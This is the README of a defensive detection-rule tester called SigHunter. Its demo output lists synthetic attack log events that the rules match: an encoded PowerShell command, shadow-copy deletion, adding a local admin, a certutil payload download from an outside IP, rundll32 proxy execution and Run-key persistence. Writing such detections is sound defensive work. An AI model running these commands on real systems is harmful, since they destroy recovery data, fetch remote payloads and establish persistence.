# SigHunter - Sigma-style detection rule testing

By **Cyberjay**. Write detection rules as JSON (an honest subset of Sigma: field selections with `contains`/`contains_all`/`windash`/`equals`/`startswith`/`endswith`/`regex`, list = OR (`contains_all` = every term required), `all`/`any` condition), run them over JSON-lines log samples, and see exactly which events fire - plus a per-rule hit-rate tuning view - before a rule ever reaches a SIEM. Ships 8 starter rules mapped to MITRE ATT&CK. The `windash` modifier expands a dash-prefixed value to every flag spelling PowerShell accepts (`-enc`, `/enc`, en/em dash, horizontal bar), the evasion fixed upstream in SigmaHQ PR #6806, so the encoded-command rule catches slash and Unicode-dash variants, not only the hyphen form.

Stdlib-only Python 3.11+, fully offline, synthetic sample data only.
A single-file offline UI lives at `ui/index.html` - paste a log + search string and verify the match in-browser.

## Quick start

```bash
python3 sighunter.py --demo
python3 sighunter.py --rules samples/rules.json --logs samples/logs.jsonl
python3 sighunter.py --logs events.jsonl --json
```

## Demo (real output)

```text
$ python3 sighunter.py --demo
SigHunter: 7 hit(s) across 8 event(s), 8 rule(s)
  [HIGH] PowerShell encoded command (T1059.001) on event #0: powershell.exe -nop -w hidden -encodedcommand SQBFAFgA
  [CRITICAL] Shadow copy deletion (T1490) on event #2: vssadmin delete shadows /all /quiet
  [MEDIUM] Failed logon burst marker (T1110) on event #3: {'EventID': 4625, 'User': 'svc-backup', 'IpAddress': '203.0.113.9'}
  [HIGH] New local admin added (T1136.001) on event #4: net localgroup administrators jdoe /add
  [HIGH] Suspicious rundll32 proxy execution (T1218.011) on event #5: rundll32 C:\Users\jdoe\AppData\Local\Temp\update.dll,Start
  [HIGH] Certutil download (T1105) on event #6: certutil.exe -urlcache -f https://203.0.113.9/payload.exe C:\Users\Public\p.exe
  [HIGH] Registry Run key persistence (T1547.001) on event #7: reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\Users\jdoe\AppData\Local\Temp\p.exe
Tuning view (hit rate - high rates on benign data mean tune before SIEM):
  PowerShell encoded command: 1 hit(s), 12.5% of events
  Credential dumping tool name: 0 hit(s), 0.0% of events
  Suspicious rundll32 proxy execution: 1 hit(s), 12.5% of events
  New local admin added: 1 hit(s), 12.5% of events
  Shadow copy deletion: 1 hit(s), 12.5% of events
  Failed logon burst marker: 1 hit(s), 12.5% of events
  Certutil download: 1 hit(s), 12.5% of events
  Registry Run key persistence: 1 hit(s), 12.5% of events
```

## MITRE ATT&CK mapping

| Technique | Where it applies |
|---|---|
| PowerShell (T1059.001) | Encoded-command rule |
| LSASS Memory (T1003.001) | Credential-dumping tool names |
| Rundll32 (T1218.011) | Proxy execution from user-writable paths |
| Local Account (T1136.001) | New local admin |
| Inhibit System Recovery (T1490) | Shadow-copy deletion |
| Brute Force (T1110) | Failed-logon marker (aggregate in SIEM) |
| Ingress Tool Transfer (T1105) | Certutil download (`-urlcache` + URL) |
| Registry Run Keys (T1547.001) | `reg add` Run/RunOnce persistence |

## Tests

```bash
pip install pytest
python -m pytest tests -q   # 18 tests
```

CI runs the suite on Python 3.11 and 3.12 (`.github/workflows/tests.yml`).

## Limitations

- Subset of Sigma, not a Sigma compiler: no aggregations, correlations or backend conversion.
- Field names must match your log schema; normalise (e.g. ECS/Sysmon) before hunting.
- Single-event rules cannot express bursts - that belongs in the SIEM.

## Roadmap

- Import real Sigma YAML (optional PyYAML) and report unsupported features explicitly.
- Benign-corpus regression mode: fail CI if a rule fires on known-good logs.
- Rule coverage report against a MITRE ATT&CK matrix export.

## Safety

Defensive use on systems/data you own or are authorised to analyse.
No network calls, no active scanning, no automated containment.
See `SECURITY.md`.

## License

MIT, see [LICENSE](LICENSE). Built by Cyberjay.
